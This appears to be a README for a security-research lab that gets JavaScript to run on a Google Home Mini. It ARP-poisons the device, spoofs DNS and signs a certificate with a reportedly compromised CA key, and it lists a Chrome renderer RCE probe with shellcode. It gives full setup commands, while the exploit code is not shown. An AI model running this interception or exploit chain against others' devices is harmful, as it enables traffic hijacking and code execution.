# Cast-MITM lab — JS execution in `cast_shell`

Reproducible lab behind `notes/jse-via-dmr-mitm.md`. It intercepts the HTTPS
traffic of a stock Google Home Mini gen 1 (fw 3.78.540761, Chrome/92.0.4515.0)
with a leaf certificate signed by the compromised eMudhra intermediate
`EM DV TLS CA - G3B`, and serves `probe.html` in place of the Default Media
Receiver page (`CC1AD845`). Result: our JavaScript runs inside `cast_shell`.

Non-destructive: nothing is written to the device. The lab ARP-poisons the
target and the gateway for the duration of the run (the device's cloud
features are proxied/pass-through), and all iptables/ARP state is removed on
exit. Use only on devices you own.

## Files

| File | Purpose |
| --- | --- |
| `Dockerfile` | lab image (`python:3.12-slim` + `dnsmasq dsniff tcpdump iptables nmap` + `pychromecast`) |
| `mint_leaf.sh` | builds `tls/chain.pem` + `tls/leaf.key` from the eMudhra hierarchy (scalar 156) |
| `p384_scalar_key.py` | reconstructs the P-384 intermediate key from its small scalar (stdlib only) |
| `mitm_server.py` | HTTPS :4443 interception proxy + HTTP :8080; swaps DMR `app.html` for `probe.html`; collects `/probe-log` |
| `probe.html` | JS probe: UA, WebSQL/SQLite availability, globals; POSTs to `https://www.gstatic.com/probe-log` |
| `rce-1364-arm32.html` | CVE-2022-1364 renderer RCE probe (OOB → arbitrary R/W → wasm code page → ARM32 shellcode getpid); self-OOM watchdog so the next LAUNCH refetches app.html |
| `run_cast_mitm.sh` | container entrypoint: ip_forward, iptables redirects, dnsmasq, MITM server, tcpdump, arpspoof, cleanup trap |
| `launch_dmr.py` | sends Cast LAUNCH for `CC1AD845` (triggers the receiver page fetch) |

## Requirements

- Linux host with Wi-Fi on the same L2 as the Mini; Docker; root-less via a
  privileged container is enough (no `sudo` on the host needed).
- Set `MINI_IP`, `GATEWAY_IP`, `IFACE`, `LAB_IP` (this host's LAN address).

## Steps

```bash
# 1. build the lab image
docker build -t hackoogle-lab scripts/cast-mitm-lab

# 2. mint the TLS chain (downloads public emSign certs, derives scalar-156 key)
bash scripts/cast-mitm-lab/mint_leaf.sh            # -> scripts/cast-mitm-lab/tls/

# 3. start the lab (keep it running in one terminal)
docker run --rm -it --privileged --network host \
  -v "$PWD/scripts/cast-mitm-lab:/work" -w /work \
  -e MINI_IP=192.168.1.29 -e GATEWAY_IP=192.168.1.1 \
  -e IFACE=wlp0s20f3 -e LAB_IP=192.168.1.24 \
  hackoogle-lab bash /work/run_cast_mitm.sh

# 4. trigger the Default Media Receiver page load (in another terminal)
docker exec -it <container> python3 /work/launch_dmr.py 192.168.1.29
#    or: pip install pychromecast && python3 scripts/cast-mitm-lab/launch_dmr.py 192.168.1.29

# 5. results
cat scripts/cast-mitm-lab/logs/mitm.log        # "PROBE SERVED" + "PROBE-LOG ..."
cat scripts/cast-mitm-lab/logs/tls_errors.log  # should be empty: cert accepted
cat scripts/cast-mitm-lab/logs/posts.jsonl     # probe output
```

Stop the lab with Ctrl-C / `docker stop`: the trap deletes the iptables rules
and kills arpspoof. The device's normal connectivity returns after the ARP
cache expires (tens of seconds).

## Expected observations

- After ARP poisoning: the device's DNS (even to `8.8.8.8`) is redirected to
  dnsmasq (`logs/dns.log`), HTTP `generate_204` gets 204, HTTPS is redirected
  to `:4443` and accepted (no `TLS-FAIL`).
- `baseconfig` is pass-through proxied (`logs/proxy.log` shows
  `GET https://clients3.google.com/cast/chromecast/device/baseconfig?... 200`).
- After `launch_dmr.py`: `GET host=www.gstatic.com /cast/sdk/default_receiver/1.0/app.html?...`
  → `PROBE SERVED` → `/probe-log` POSTs with
  `Chrome/92.0.4515.0 ... CrKey/1.56.500000 DeviceType/SmartSpeaker`,
  `websql: false`.

## Caveats

- The eMudhra intermediate key is public because of a real CA compromise
  (Oct 2026); modern clients distrust it. It is used here **only** to talk to
  the owner's device on the owner's LAN, which is the only reason a legacy
  trust store accepts it. Do not use outside that scope.
- Without the ARP/DNS interception the same leaf is useless; the device only
  accepts it because it still trusts `emSign ECC Root CA - G3`.
- The receiver page may be served from cast_shell's cache on some paths; here
  the launch after a fresh baseconfig fetch always produced the `app.html`
  request (and a power cycle also loads it).
- All device identifiers (serial, MAC, `ln` hash) are redacted in `evidence/`.
